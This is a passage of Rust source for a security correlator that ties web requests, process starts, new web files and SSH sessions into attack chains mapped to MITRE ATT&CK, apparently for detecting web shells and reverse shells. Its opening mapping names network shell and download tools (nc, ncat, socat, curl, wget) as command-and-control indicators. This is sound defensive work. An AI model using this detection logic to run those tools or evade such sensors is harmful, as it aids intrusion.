        b if b.starts_with("python") => ("TA0002", "T1059.006"),
        "perl" | "ruby" | "php" => ("TA0002", "T1059"),
        "curl" | "wget" => ("TA0011", "T1105"),
        "nc" | "ncat" | "netcat" | "socat" => ("TA0011", "T1095"),
        _ => ("TA0002", "T1059"),
    }
}

fn request_spec(w: &Web) -> Spec {
    let (o, by) = web_outcome(w.status);
    Spec::new(
        "request",
        w.ts_ms,
        if w.log_time { "log" } else { "inferred" },
        "weblog",
        json!({"method": w.method, "path": scrub_path(&w.path), "status": w.status, "size": w.size.min(u32::MAX as u64), "ip": ip_text(&w.ip).unwrap_or_default()}),
    )
    .at("TA0001", "T1190")
    .outcome(o, by)
}

fn proc_props(p: &Proc, with_argv: bool) -> Value {
    let mut m = Map::new();
    m.insert("pid".into(), json!(p.pid));
    m.insert("ppid".into(), json!(p.ppid));
    if let Some(u) = p.uid {
        m.insert("uid".into(), json!(u));
    }
    m.insert("comm".into(), json!(scrub(&p.comm, 64)));
    if !p.file.is_empty() {
        m.insert("exe".into(), json!(scrub_file(&p.file, 300)));
    }
    if with_argv && !p.args.is_empty() {
        m.insert("argv".into(), json!(scrub(&p.args, 300)));
    }
    if !p.container.is_empty() {
        m.insert("container".into(), json!(scrub(&p.container, 64)));
    }
    Value::Object(m)
}

fn process_spec(p: &Proc) -> Spec {
    let (ph, mi) = proc_phase(base_of(&p.file));
    Spec::new("process", p.ts_ms, "exact", "ebpf_exec", proc_props(p, true)).at(ph, mi).conf(0.98).outcome("succeeded", "kernel_exec")
}

/// the web worker that started the program: known only from the parent fields of the exec event
fn worker_spec(p: &Proc) -> Spec {
    let mut m = Map::new();
    m.insert("pid".into(), json!(p.ppid));
    m.insert("comm".into(), json!(scrub(&p.pcomm, 64)));
    m.insert("role".into(), json!("web_worker"));
    m.insert("partial".into(), json!(true));
    if !p.container.is_empty() {
        m.insert("container".into(), json!(scrub(&p.container, 64)));
    }
    Spec::new("process", p.ts_ms, "inferred", "ebpf_exec_parent", Value::Object(m)).at("TA0002", "").conf(0.9)
}

impl Chain {
    fn node(&mut self, s: Spec) -> String {
        if self.nodes.len() + 1 >= chainwire::MAX_NODES {
            self.dropped += 1;
            return String::new();
        }
        self.next_node += 1;
        let id = format!("n{}", self.next_node);
        let props = match s.props {
            Value::Object(m) => m,
            _ => Map::new(),
        };
        self.nodes.push(CNode {
            id: id.clone(),
            kind: s.kind,
            ts: s.ts,
            t_prec: s.t_prec,
            source: s.source,
            conf: s.conf,
            phase: s.phase,
            mitre: s.mitre,
            props,
            outcome: s.outcome,
            outcome_by: s.outcome_by,
        });
        id
    }

    fn edge(&mut self, from: &str, to: &str, kind: &'static str, conf: f32, source: &'static str) {
        if from.is_empty() || to.is_empty() || from == to || self.edges.len() >= chainwire::MAX_EDGES {
            return;
        }
        if self.edges.iter().any(|e| e.from == from && e.to == to && e.kind == kind) {
            return;
        }
        self.edges.push(CEdge { from: from.into(), to: to.into(), kind, conf, source });
    }

    fn gap(&mut self, a: &str, b: &str, reason: &'static str) {
        if a.is_empty() || self.gap_list.len() >= chainwire::MAX_GAPS || self.gap_list.iter().any(|g| g.reason == reason && g.between.first().map(String::as_str) == Some(a)) {
            return;
        }
        let mut between = vec![a.to_string()];
        if !b.is_empty() && b != a {
            between.push(b.to_string());
        }
        self.gap_list.push(CGap { between, reason });
    }

    fn request(&mut self, w: &Web) -> String {
        let sp = scrub_path(&w.path);
        if let Some(n) = self.nodes.iter().find(|n| n.kind == "request" && n.ts == w.ts_ms && n.props.get("path").and_then(|p| p.as_str()) == Some(sp.as_str())) {
            return n.id.clone();
        }
        let id = self.node(request_spec(w));
        // the time is the moment the line was read, not the time of the request: say so
        if !w.log_time {
            self.gap(&id, "", "log_delay");
        }
        id
    }

    /// a text link for the local log; bounded (`MAX_LINKS`)
    fn link(&mut self, l: Link, front: bool) {
        if self.links.len() >= MAX_LINKS {
            return;
        }
        if front {
            self.links.insert(0, l);
        } else {
            self.links.push(l);
        }
    }

    fn file_node(&self, path: &str) -> Option<&CNode> {
        self.nodes.iter().find(|n| n.kind == "file" && n.props.get("path").and_then(|p| p.as_str()) == Some(path))
    }

    /// the process node that fits a writer named by `lineage` (the writer first, then its parents): same name, started before
    /// the write, and the same parents as far as the chain knows them (at least one parent must agree). Unique or nothing.
    fn lineage_node(&self, lineage: &[String], ts: i64) -> Option<String> {
        let first = lineage.first()?;
        let parent_of = |id: &str| self.edges.iter().find(|e| e.kind == "spawns" && e.to == id).map(|e| e.from.clone());
        let comm_of = |id: &str| self.nodes.iter().find(|n| n.id == id).and_then(|n| n.props.get("comm").and_then(|c| c.as_str()).map(String::from));
        let mut hit: Option<String> = None;
        for n in self.nodes.iter().filter(|n| n.kind == "process" && n.ts <= ts + TOL_MS && ts - n.ts <= NET_WINDOW_MS) {
            if n.props.get("comm").and_then(|c| c.as_str()) != Some(first.as_str()) {
                continue;
            }
            let (mut cur, mut agree) = (n.id.clone(), 0);
            for want in &lineage[1..] {
                let Some(p) = parent_of(&cur) else { break };
                if comm_of(&p).as_deref() == Some(want.as_str()) {
                    agree += 1;
                    cur = p;
                } else {
                    agree = 0;
                    break;
                }
            }
            if agree >= 1 {
                if hit.is_some() {
                    return None; // two candidates: no guess
                }
                hit = Some(n.id.clone());
            }
        }
        hit
    }

    /// A file of unknown writer that the chain itself points to (M7): a request of the chain names it by path, or a program of
    /// the chain was started within 30 s before it with the file's name in its command line. Returns that node.
    fn names_file(&self, path: &str, ts: i64) -> Option<String> {
        if let Some(n) = self.nodes.iter().find(|n| n.kind == "request" && n.ts <= ts + LATE_MS && n.props.get("path").and_then(|p| p.as_str()).is_some_and(|rp| path_matches(rp, path))) {
            return Some(n.id.clone());
        }
        let base = base_of(path);
        if base.len() < 3 {
            return None;
        }
        self.nodes
            .iter()
            .filter(|n| n.kind == "process" && n.ts <= ts + TOL_MS && ts - n.ts <= 30_000)
            .find(|n| n.props.get("argv").and_then(|a| a.as_str()).is_some_and(|a| a.contains(base)))
            .map(|n| n.id.clone())
    }

    fn kind_add(&mut self, k: &'static str) {
        if !self.kinds.contains(&k) {
            self.kinds.push(k);
        }
    }

    fn start_ms(&self) -> i64 {
        self.nodes.iter().map(|n| n.ts).min().unwrap_or(0)
    }

    fn last_ms(&self) -> i64 {
        self.nodes.iter().map(|n| n.ts).max().unwrap_or(0).max(self.links.last().map(|l| l.t).unwrap_or(0))
    }

    /// The document `tyrosec.chain/1` for this chain (not yet bounded; see `wire_json`)
    pub fn wire_raw(&self, sensor: &str) -> Value {
        let t0 = self.start_ms();
        let mut order: Vec<&CNode> = self.nodes.iter().collect();
        order.sort_by_key(|n| n.ts); // stable: equal times keep their order
        let mut nodes: Vec<Value> = order
            .iter()
            .map(|n| {
                let mut o = json!({
                    "id": n.id, "kind": n.kind, "t": (n.ts - t0).clamp(0, chainwire::MAX_T), "t_prec": n.t_prec, "source": n.source,
                    "conf": n.conf, "props": n.props, "outcome": n.outcome,
                });
                if !n.phase.is_empty() {
                    o["phase"] = json!(n.phase);
                }
                if !n.mitre.is_empty() {
                    o["mitre"] = json!(n.mitre);
                }
                if !n.outcome_by.is_empty() {
                    o["outcome_by"] = json!(n.outcome_by);
                }
                o
            })
            .collect();
        let mut edges: Vec<Value> = self.edges.iter().map(|e| json!({"from": e.from, "to": e.to, "type": e.kind, "conf": e.conf, "source": e.source})).collect();
        let mut gaps: Vec<Value> = self.gap_list.iter().map(|g| json!({"between": g.between, "reason": g.reason})).collect();
        if self.dropped > 0 {
            let id = format!("n{}", self.next_node + 1);
            let last = order.last().map(|n| n.id.clone()).unwrap_or_default();
            nodes.push(json!({"id": id, "kind": "more", "t": (self.last_ms() - t0).clamp(0, chainwire::MAX_T), "t_prec": "inferred", "source": "agent", "conf": 1.0,
                              "props": {"n": self.dropped}, "outcome": "unknown"}));
            if !last.is_empty() {
                gaps.push(json!({"between": [last], "reason": "truncated"}));
            }
        }
        edges.truncate(chainwire::MAX_EDGES);
        gaps.truncate(chainwire::MAX_GAPS);
        let state = if sensor == "on" && self.gaps > 0 { "degraded" } else { sensor };
        json!({
            "schema": chainwire::SCHEMA, "id": self.id, "t0": t0, "sensor": state, "conf": (self.confidence as f64).clamp(0.0, 1.0),
            "score": self.score.min(100_000), "lost": self.gaps, "truncated": self.dropped,
            "nodes": nodes, "edges": edges, "gaps": gaps,
        })
    }

    /// The bounded, checked wire text (<= 16 KB). Too big: first the command lines go, then long paths, then the tail of
    /// the story is summarized in the `more` node. `None` = the document is invalid (counted by the sender, not sent).
    pub fn wire_json(&self, sensor: &str) -> Option<String> {
        self.wire_try(sensor).ok()
    }

    /// like `wire_json`, with the reason when it fails
    pub fn wire_try(&self, sensor: &str) -> Result<String, String> {
        let mut raw = self.wire_raw(sensor);
        let mut last = String::from("too large");
        for stage in 0..5 {
            match chainwire::normalize(&raw) {
                Ok(n) => {
                    if let Ok(t) = serde_json::to_string(&n) {
                        if t.len() <= chainwire::MAX_WIRE {
                            return Ok(t);
                        }
                    }
                }
                Err(e) => last = e,
            }
            match stage {
                0 => strip_prop(&mut raw, "argv", None),
                1 => strip_prop(&mut raw, "path", Some(80)),
                2 => strip_prop(&mut raw, "exe", None),
                3 => keep_first_nodes(&mut raw, 10),
                _ => {}
            }
        }
        Err(last)
    }
}

fn strip_prop(doc: &mut Value, key: &str, shorten: Option<usize>) {
    if let Some(nodes) = doc.get_mut("nodes").and_then(|n| n.as_array_mut()) {
        for n in nodes {
            if let Some(p) = n.get_mut("props").and_then(|p| p.as_object_mut()) {
                match shorten {
                    None => {
                        p.remove(key);
                    }
                    Some(max) => {
                        if let Some(s) = p.get(key).and_then(|v| v.as_str()) {
                            let short: String = s.chars().take(max).collect();
                            p.insert(key.into(), json!(short));
                        }
                    }
                }
            }
        }
    }
}

/// last resort: keep the first `keep` nodes, count the rest in one `more` node (edges and gaps to removed nodes go)
fn keep_first_nodes(doc: &mut Value, keep: usize) {
    let Some(nodes) = doc.get("nodes").and_then(|n| n.as_array()).cloned() else { return };
    if nodes.len() <= keep {
        return;
    }
    let kept: Vec<Value> = nodes.iter().take(keep).cloned().collect();
    let ids: Vec<String> = kept.iter().filter_map(|n| n["id"].as_str().map(String::from)).collect();
    let left = (nodes.len() - keep) as u64 + doc["truncated"].as_u64().unwrap_or(0);
    let last = ids.last().cloned().unwrap_or_default();
    let t = kept.last().map(|n| n["t"].clone()).unwrap_or(json!(0));
    let mut kept = kept;
    kept.push(json!({"id": "n99", "kind": "more", "t": t, "t_prec": "inferred", "source": "agent", "conf": 1.0, "props": {"n": left}, "outcome": "unknown"}));
    let has = |v: &Value| v.as_str().is_some_and(|x| ids.iter().any(|i| i == x));
    let edges: Vec<Value> = doc["edges"].as_array().cloned().unwrap_or_default().into_iter().filter(|e| has(&e["from"]) && has(&e["to"])).collect();
    let mut gaps: Vec<Value> =
        doc["gaps"].as_array().cloned().unwrap_or_default().into_iter().filter(|g| g["between"].as_array().is_some_and(|b| b.iter().all(has))).collect();
    gaps.push(json!({"between": [last], "reason": "truncated"}));
    doc["nodes"] = Value::Array(kept);
    doc["edges"] = Value::Array(edges);
    doc["gaps"] = Value::Array(gaps);
    doc["truncated"] = json!(left);
}

struct Node {
    p: Proc,
    /// index of the chain this process started (by the web parent)
    root: Option<u64>,
}

#[derive(Default)]
pub struct Correlator {
    web: VecDeque<Web>,
    procs: HashMap<u32, Node>,
    files: VecDeque<(i64, String, u32)>,
    /// new web files that wait for the upload request that made them (the log line comes after the write): (time, path, writer pid, writer exe)
    pending_files: VecDeque<(i64, String, u32, String)>,
    /// open chains by stable number (a position in a list moved when the old ones were cut: M7)
    chains: BTreeMap<u64, Chain>,
    next_chain: u64,
    /// chain ids of the last `KEEP_MS` (id -> time), against double reports
    ids: HashMap<String, i64>,
    last_sweep: i64,
    gaps: VecDeque<i64>,
    now_ms: i64,
    /// ids of chains that were merged into another one (the sender must not send them on their own)
    retired: Vec<String>,
    /// no kernel sensor: web log and new files only
    pub minimal: bool,
    /// factor from the inventory: a vulnerable component on the host weighs more (1 = unknown/none)
    pub vuln_factor: u32,
    /// open SSH sessions by the pid of the sshd session process (0.9.21)
    sessions: HashMap<u32, Sess>,
    /// parent pid -> (time, session pid it belongs to): the walk up the parents is not repeated for every program start
    sess_memo: HashMap<u32, (i64, Option<u32>)>,
    /// shells and tools that were seen below a session: pid -> session pid. The process table of the correlator forgets old
    /// programs after two minutes, an administrator's shell lives for hours
    members: HashMap<u32, Member>,
}

/// A shell or tool that was seen below a session. It is believed only while it is the same process: a pid is given out again (M2)
struct Member {
    /// session pid it belongs to
    sp: u32,
    /// parent at the time of the start: an exec of the same pid below ANOTHER parent is another process
    ppid: u32,
    /// time of its start (sensor) and of its last use
    ts: i64,
    last: i64,
    /// start time from `/proc/<pid>/stat` (clock ticks since boot) when it could be read AND the process name matched (the agent may be in
    /// another pid namespace than the sensor); `None` = not verifiable, then only the idle time limits the entry
    start: Option<u64>,
}


/// An SSH session that is the root of a chain
struct Sess {
    idx: u64,
    ts: i64,
    /// id of the login node
    login: String,
    /// kernel audit session id and login uid of the session process (`/proc/<pid>/sessionid`, `loginuid`): joins programs whose
    /// parents are gone (`nohup cmd &` is re-parented to init); `None` = not readable or not set
    ids: Option<(u32, u32)>,
    /// uid of the login name: the first program of a session is a child of the user process of sshd and runs as this user
    uid: Option<u32>,
    /// the pid of the log is the pid of an sshd process of THIS pid namespace (`/proc/<pid>/comm` begins with `sshd`): the parent walk and
    /// the exit of the process can be trusted. Otherwise (agent in a container, WSL) only the weak link by user and time exists.
    verified: bool,
    /// start time of the session process (`/proc/<pid>/stat`, field 22) while `verified`: a pid that is given out again is another process
    start: Option<u64>,
    /// the first program of the session was found by user and time (once per session, M1)
    first_done: bool,
}

/// `(name, start time in clock ticks)` of a process from `/proc/<pid>/stat` (name in parentheses, may contain spaces and brackets: the
/// fields start after the LAST `)`; field 22 is the 20th after it)
fn proc_stat(pid: u32) -> Option<(String, u64)> {
    let t = std::fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
    let (head, rest) = t.rsplit_once(')')?;
    let comm = head.split_once('(')?.1.to_string();
    Some((comm, rest.split_whitespace().nth(19)?.parse().ok()?))
}

/// a member that is not used for this long and cannot be verified by its start time is forgotten (M2)
const MEMBER_IDLE_MS: i64 = 30 * 60_000;

/// uid of a login name from `/etc/passwd` (no NSS, no network: a name that is not in the file is simply not found)
fn uid_of_name(name: &str) -> Option<u32> {
    if name.is_empty() || name.contains(':') || name.len() > 64 {
        return None;
    }
    let t = std::fs::read_to_string("/etc/passwd").ok()?;
    t.lines().find_map(|l| {
        let mut f = l.split(':');
        (f.next()? == name).then(|| f.nth(1)?.parse().ok()).flatten()
    })
}

/// the first program of a session may start this long before the log line of the login (the journal is late) or after it
const FIRST_BACK_MS: i64 = 5_000;
const FIRST_AFTER_MS: i64 = 30_000;
/// the parent of the first program (the user process of sshd) belongs to the session when it did not start later than this after the log line
const FIRST_PARENT_SLACK_MS: i64 = 1_000;

/// `(sessionid, loginuid)` of a process; the "not set" value (-1) and an unreadable file are `None`
fn audit_ids(pid: u32) -> Option<(u32, u32)> {
    let rd = |f: &str| std::fs::read_to_string(format!("/proc/{pid}/{f}")).ok().and_then(|t| t.trim().parse::<u32>().ok());
    let (ses, auid) = (rd("sessionid")?, rd("loginuid")?);
    (ses != u32::MAX && auid != u32::MAX).then_some((ses, auid))
}

/// parent pid from `/proc/<pid>/stat` (the name may contain spaces and brackets: the fields start after the LAST `)`)
fn proc_ppid(pid: u32) -> Option<u32> {
    let t = std::fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
    t.rsplit_once(')')?.1.split_whitespace().nth(1)?.parse().ok()
}

/// the method as the document names it (the property is eight characters long)
fn short_method(m: &str) -> &'static str {
    match m {
        "password" => "password",
        "publickey" => "pubkey",
        m if m.starts_with("keyboard") => "kbd-int",
        "hostbased" => "host",
        "gssapi-with-mic" | "gssapi-keyex" => "gssapi",
        _ => "other",
    }
}

fn is_private(ip: &str) -> bool {
    match ip.parse::<std::net::IpAddr>() {
        Ok(std::net::IpAddr::V4(a)) => a.is_private() || a.is_loopback() || a.is_link_local() || a.is_unspecified(),
        Ok(std::net::IpAddr::V6(a)) => a.is_loopback() || a.is_unspecified() || (a.segments()[0] & 0xfe00) == 0xfc00,
        Err(_) => true,
    }
}

fn fnv(s: &str) -> u32 {
    let mut h: u32 = 0x811c_9dc5;
    for b in s.bytes() {
        h ^= b as u32;
        h = h.wrapping_mul(0x0100_0193);
    }
    h
}

impl Correlator {
    fn age(&mut self, now: i64) {
        self.now_ms = self.now_ms.max(now);
        let cut = self.now_ms - KEEP_MS;
        while self.web.front().is_some_and(|w| w.ts_ms < cut) || self.web.len() >= MAX_WEB {
            self.web.pop_front();
        }
        while self.files.front().is_some_and(|f| f.0 < cut) || self.files.len() >= MAX_FILES {
            self.files.pop_front();
        }
        while self.gaps.front().is_some_and(|g| *g < cut) {
            self.gaps.pop_front();
        }
        let pcut = self.now_ms - LATE_MS - 4 * TOL_MS;
        while self.pending_files.front().is_some_and(|f| f.0 < pcut) {
            self.pending_files.pop_front();
        }
        // by time, not only by size (M7): processes, ids and chains older than KEEP_MS cannot be joined any more; PIDs are
        // reused, so an old node must not adopt a new child. At most once a second (the maps can be large).
        if self.now_ms - self.last_sweep >= 1_000 || self.procs.len() > MAX_PROCS || self.ids.len() > MAX_PROCS || self.chains.len() > 500 {
            self.last_sweep = self.now_ms;
            self.procs.retain(|_, n| n.p.ts_ms >= cut);
            let now = self.now_ms;
            self.sessions.retain(|_, x| now - x.ts < SESSION_MS);
            let open = &self.sessions;
            let before = self.members.len() + open.len();
            // a member that cannot be verified by its start time and is idle for half an hour is forgotten (pid reuse, M2)
            self.members.retain(|_, m| open.contains_key(&m.sp) && (m.start.is_some() || now - m.last < MEMBER_IDLE_MS));
            if self.members.len() + open.len() != before {
                self.sess_memo.clear();
            }
            if open.is_empty() {
                SESS_OPEN.store(false, Ordering::Relaxed);
            }
            if self.sess_memo.len() > 4_096 {
                self.sess_memo.clear();
            }
            self.sess_memo.retain(|_, (t, _)| now - *t < SESSION_MEMO_MS);
            self.ids.retain(|_, t| *t >= cut);
            let live: HashSet<u64> = self.sessions.values().map(|x| x.idx).collect();
            self.chains.retain(|k, c| c.last_ms() >= cut || live.contains(k));
            if self.procs.len() > MAX_PROCS {
                self.procs.clear();
            }
            if self.ids.len() > MAX_PROCS {
                self.ids.clear();
            }
        }
        // stable numbers: cutting the oldest chains leaves the roots of the others valid
        if self.chains.len() > 500 {
            let drop = self.chains.len() - 250;
            let old: Vec<u64> = self.chains.keys().take(drop).copied().collect();
            for k in old {
                self.chains.remove(&k);
            }
        }
    }

    pub fn web(&mut self, w: Web) -> Vec<Chain> {
        self.age(w.ts_ms);
        let t = w.ts_ms;
        self.web.push_back(w.clone());
        let mut out: Vec<Chain> = Vec::new();
        let noise = NOISE.contains(&w.status);
        let vf = self.vuln_factor.max(1);
        // 1. a program that started without a request in the log: this line may be its request (logged when the request ended)
        if !noise {
            let sp = scrub_path(&w.path);
            let names_file = self.names_known_file(&w.path);
            let mut attached: Vec<u64> = Vec::new();
            for (k, ch) in self.chains.iter_mut() {
                let Some((et, wid)) = ch.late.clone() else { continue };
                let near = t >= et - TOL_MS && t <= et + LATE_MS;
                // a long request (reverse shell) is logged when it ends: only the name of a file the chain knows ties it back
                let by_file = names_file && t >= et - TOL_MS && t <= et + NET_WINDOW_MS;
                if !(near || by_file) {
                    continue;
                }
                // the hole at the worker is closed; the request itself may bring its own `log_delay` (read time instead of log time)
                ch.gap_list.retain(|g| g.reason != "log_delay");
                let rid = ch.request(&w);
                ch.edge(&rid, &wid, "triggers", if near { 0.9 } else { 0.5 }, if near { "timing" } else { "path_match" });
                ch.late = None;
                ch.confidence = if near { 1.0 } else { 0.5 };
                ch.link(Link { t, kind: "web", text: format!("{} {} -> {} ({} B) from {}", w.method, sp, w.status, w.size, w.ip) }, true);
                ch.kind_add("web");
                ch.score += (if w.status < 300 || w.status >= 500 { 2 } else { 1 }) * vf;
                attached.push(*k);
                out.push(ch.clone());
            }
            // the request names a file of ANOTHER chain (web shell uploaded earlier): one story, not two
            for k in attached {
                let target = self.chains.iter().find(|(k2, c)| **k2 != k && c.nodes.iter().any(|n| n.kind == "file" && n.props.get("path").and_then(|p| p.as_str()).is_some_and(|f| path_matches(&w.path, f)))).map(|(k2, _)| *k2);
                if let Some(dst) = target {
                    let src_id = self.chains.get(&k).map(|c| c.id.clone());
                    self.merge(k, dst);
                    out.retain(|c| Some(&c.id) != src_id.as_ref());
                    if let Some(d) = self.chains.get(&dst) {
                        out.retain(|c| c.id != d.id);
                        out.push(d.clone());
                    }
                }
            }
        }
        // 2. a new web file that waited for its upload request: this POST made it (the line comes after the write)
        if !noise && matches!(w.method.as_str(), "POST" | "PUT") && (200..400).contains(&w.status) && !self.pending_files.is_empty() {
            let ready: Vec<(i64, String, u32, String)> = self.pending_files.iter().filter(|f| t >= f.0 - TOL_MS && t <= f.0 + LATE_MS).cloned().collect();
            if !ready.is_empty() {
                self.pending_files.retain(|f| !(t >= f.0 - TOL_MS && t <= f.0 + LATE_MS));
                if let Some(ch) = self.upload_chain(&w, &ready) {
                    out.push(ch);
                }
            }
        }
        // 3. a later request to a file that a chain knows (web shell used): the chain grows by that request
        // (only while a new web file is recent: the loop below must cost nothing on a busy server)
        if !noise && !self.files.is_empty() {
            let mut touched = Vec::new();
            let sp = scrub_path(&w.path);
            for (k, ch) in self.chains.iter_mut() {
                let Some(file_id) = ch
                    .nodes
                    .iter()
                    .find(|n| n.kind == "file" && n.ts <= t && n.props.get("path").and_then(|p| p.as_str()).is_some_and(|f| path_matches(&w.path, f)))
                    .map(|n| n.id.clone())
                else {
                    continue;
                };
                let existing = ch.nodes.iter().find(|n| n.kind == "request" && n.ts == w.ts_ms && n.props.get("path").and_then(|p| p.as_str()) == Some(sp.as_str())).map(|n| n.id.clone());
                let rid = match existing {
                    Some(id) => id,
                    None => {
                        if ch.nodes.iter().filter(|n| n.kind == "request").count() >= MAX_REQ_NODES {
                            continue;
                        }
                        ch.score += 2;
                        ch.request(&w)
                    }
                };
                if ch.edges.iter().any(|e| e.from == rid && e.to == file_id && e.kind == "requests") {
                    continue;
                }
                ch.edge(&rid, &file_id, "requests", 0.85, "path_match");
                ch.kind_add("web");
                touched.push(*k);
            }
            for k in touched {
                if let Some(ch) = self.chains.get(&k) {
                    match out.iter_mut().find(|c| c.id == ch.id) {
                        Some(c) => *c = ch.clone(),
                        None => out.push(ch.clone()),
                    }
                }
            }
        }
        out
    }

    /// `src` becomes part of `dst`: nodes are appended under new ids, edges, gaps and process roots follow
    fn merge(&mut self, src: u64, dst: u64) {
        let Some(s) = self.chains.remove(&src) else { return };
        self.retired.push(s.id.clone());
        let Some(d) = self.chains.get_mut(&dst) else {
            self.chains.insert(src, s);
            return;
        };
        let mut map: HashMap<String, String> = HashMap::new();
        for mut n in s.nodes {
            let old = n.id.clone();
            // the same web worker (same pid) is one node in the merged chain
            if n.props.get("role").and_then(|r| r.as_str()) == Some("web_worker") {
                let known = n.props.get("pid").and_then(|p| p.as_u64()).and_then(|p| d.pidmap.get(&(p as u32)).cloned());
                if let Some(existing) = known {
                    map.insert(old, existing);
                    continue;
                }
            }
            if d.nodes.len() + 1 >= chainwire::MAX_NODES {
                d.dropped += 1;
                map.insert(old, String::new());
                continue;
            }
            d.next_node += 1;
            n.id = format!("n{}", d.next_node);
            map.insert(old, n.id.clone());
            d.nodes.push(n);
        }
        let m = |id: &str| map.get(id).cloned().unwrap_or_default();
        for e in &s.edges {
            d.edge(&m(&e.from), &m(&e.to), e.kind, e.conf, e.source);
        }
        for g in &s.gap_list {
            let a = g.between.first().map(|x| m(x)).unwrap_or_default();
            let b = g.between.get(1).map(|x| m(x)).unwrap_or_default();
            d.gap(&a, &b, g.reason);
        }
        for (pid, id) in &s.pidmap {
            let nid = m(id);
            if !nid.is_empty() {
                d.pidmap.insert(*pid, nid);
            }
        }
        if let Some((t, id)) = &s.late {
            let nid = m(id);
            if !nid.is_empty() {
                d.late = Some((*t, nid));
            }
        }
        for l in s.links.iter().cloned() {
            d.link(l, false);
        }
        d.net_seen.extend(s.net_seen.iter().take(MAX_NET).cloned());
        for k in &s.kinds {
            d.kind_add(k);
        }
        d.score += s.score;
        d.confidence = if d.confidence == 0.0 { s.confidence } else { d.confidence.min(s.confidence.max(0.01)) };
        d.gaps += s.gaps;
        d.dropped += s.dropped;
        for n in self.procs.values_mut() {
            if n.root == Some(src) {
                n.root = Some(dst);
            }
        }
    }

    /// The upload chain: the request (a POST that ended just after the files were written) and the new web files
    fn upload_chain(&mut self, w: &Web, files: &[(i64, String, u32, String)]) -> Option<Chain> {
        let (ts0, path0, _, _) = files.first()?;
        let id = format!("f{:x}-{}", fnv(path0), ts0);
        if self.ids.insert(id.clone(), *ts0).is_some() {
            return None;
        }
        let vf = self.vuln_factor.max(1);
        let mut ch = Chain { id, confidence: 0.6, gaps: self.gaps_near(*ts0), ..Default::default() };
        let rid = ch.request(w);
        for (ts, path, pid, exe) in files.iter().take(4) {
            let spath = scrub_file(path, 300);
            if ch.file_node(&spath).is_some() {
                continue;
            }
            let fid = ch.node(file_spec(*ts, &spath, *pid, exe));
            if *pid != 0 && exe_is_web_worker(exe) {
                // the writer is a web worker (fanotify): consistent with the request, but the worker is not a node
                ch.edge(&rid, &fid, "writes", 0.8, "fanotify_pid");
            } else {
                ch.edge(&rid, &fid, "writes", 0.6, "timing");
                ch.gap(&rid, &fid, if *pid == 0 { "no_writer_pid" } else { "writer_not_in_chain" });
            }
            if self.minimal {
                ch.gap(&rid, &fid, "no_sensor");
            }
            ch.link(Link { t: *ts, kind: "file", text: format!("new file {path}") }, false);
        }
        ch.link(Link { t: w.ts_ms, kind: "web", text: format!("{} {} -> {} ({} B) from {}", w.method, scrub_path(&w.path), w.status, w.size, w.ip) }, true);
        ch.score = (if w.status < 300 { 2 } else { 1 } + 3) * vf;
        ch.kind_add("web");
        ch.kind_add("file");
        let k = self.next_chain;
        self.next_chain += 1;
        self.chains.insert(k, ch.clone());
        Some(ch)
    }

    pub fn gap(&mut self, ts_ms: i64) {
        self.age(ts_ms);
        self.gaps.push_back(ts_ms);
    }

    fn gaps_near(&self, t: i64) -> u32 {
        self.gaps.iter().filter(|g| (**g - t).abs() <= WINDOW_MS + 1_000).count() as u32
    }

    /// requests that can have started a program at `t`. The access log line is written when the request ENDS: the request of a
    /// program that starts during it is logged AFTER the start (a little before only because the events of the kernel sensor
    /// are batched, `TOL_MS`). A request that was logged seconds earlier has finished and cannot have started the program.
    fn candidates(&self, t: i64) -> Vec<&Web> {
        self.web.iter().filter(|w| w.ts_ms >= t - TOL_MS && w.ts_ms <= t + LATE_MS && !NOISE.contains(&w.status)).collect()
    }

    /// does a known file (a chain's file node or a recent new web file) have the name this request path points to?
    fn names_known_file(&self, path: &str) -> bool {
        self.chains.values().any(|c| c.nodes.iter().any(|x| x.kind == "file" && x.props.get("path").and_then(|v| v.as_str()).is_some_and(|f| path_matches(path, f))))
            || self.files.iter().any(|(_, f, _)| path_matches(path, f))
    }

    /// a web-parent tool process: open a chain (or grow the chain of the file that the request names: web shell uploaded a
    /// moment ago). Without a request in the log (yet) the chain still opens - a shell below the web server is the finding,
    /// the request line may come later (`late`) or never (a reverse shell keeps its request open until it ends).
    fn try_root(&mut self, pid: u32) -> Option<Chain> {
        let p = self.procs.get(&pid)?.p.clone();
        let ts = p.ts_ms;
        let cands = self.candidates(ts);
        // a request that names a file we know (web shell uploaded a moment ago) is the one; else a POST, the nearest in time
        let picked: Option<(Web, usize)> = match cands.iter().filter(|w| self.names_known_file(&w.path)).min_by_key(|w| (w.ts_ms - ts).abs()) {
            Some(w) => Some(((**w).clone(), 1)),
            None => cands.iter().min_by_key(|w| (w.method != "POST", (w.ts_ms - ts).abs())).map(|w| ((**w).clone(), cands.len())),
        };
        let gaps = self.gaps_near(ts);
        let vf = self.vuln_factor.max(1);
        let id = format!("{}-{}", pid, ts);
        if self.ids.insert(id.clone(), ts).is_some() {
            return None;
        }
        // an upload chain that already holds the file this request names: it grows
        let known = picked.as_ref().and_then(|(w, _)| {
            self.chains.iter().find_map(|(k, c)| {
                c.nodes
                    .iter()
                    .find(|x| x.kind == "file" && x.ts <= ts + LATE_MS && x.props.get("path").and_then(|v| v.as_str()).is_some_and(|f| path_matches(&w.path, f)))
                    .map(|f| (*k, f.id.clone()))
            })
        });
        let (idx, mut ch, file_id) = match known {
            Some((k, fid)) => (k, self.chains.remove(&k)?, Some(fid)),
            None => {
                let k = self.next_chain;
                self.next_chain += 1;
                let conf = picked.as_ref().map_or(0.0, |(_, n)| 1.0 / *n as f32);
                let mut c = Chain { id: id.clone(), confidence: conf, gaps, ..Default::default() };
                // a file with this name appeared a moment ago but no upload request is known
                let fid = picked.as_ref().and_then(|(w, _)| {
                    self.files.iter().rev().find(|(t, f, _)| *t <= ts + LATE_MS && ts - *t <= NET_WINDOW_MS && path_matches(&w.path, f)).map(|(t, f, wp)| c.node(file_spec(*t, f, *wp, "")))
                });
                (k, c, fid.filter(|x| !x.is_empty()))
            }
        };
        let base = base_of(&p.file).to_string();
        let rid = picked.as_ref().map(|(w, _)| ch.request(w));
        // one worker serves many requests: the node of a worker that is already part of the chain is reused
        let wid = match ch.pidmap.get(&p.ppid) {
            Some(id) => id.clone(),
            None => ch.node(worker_spec(&p)),
        };
        let sid = ch.node(process_spec(&p));
        match (&rid, &picked) {
            (Some(rid), Some((_, n))) => {
                ch.edge(rid, &wid, "triggers", (1.0 / *n as f32).min(0.9), "timing");
                if *n > 1 {
                    ch.gap(rid, &wid, "ambiguous_request");
                }
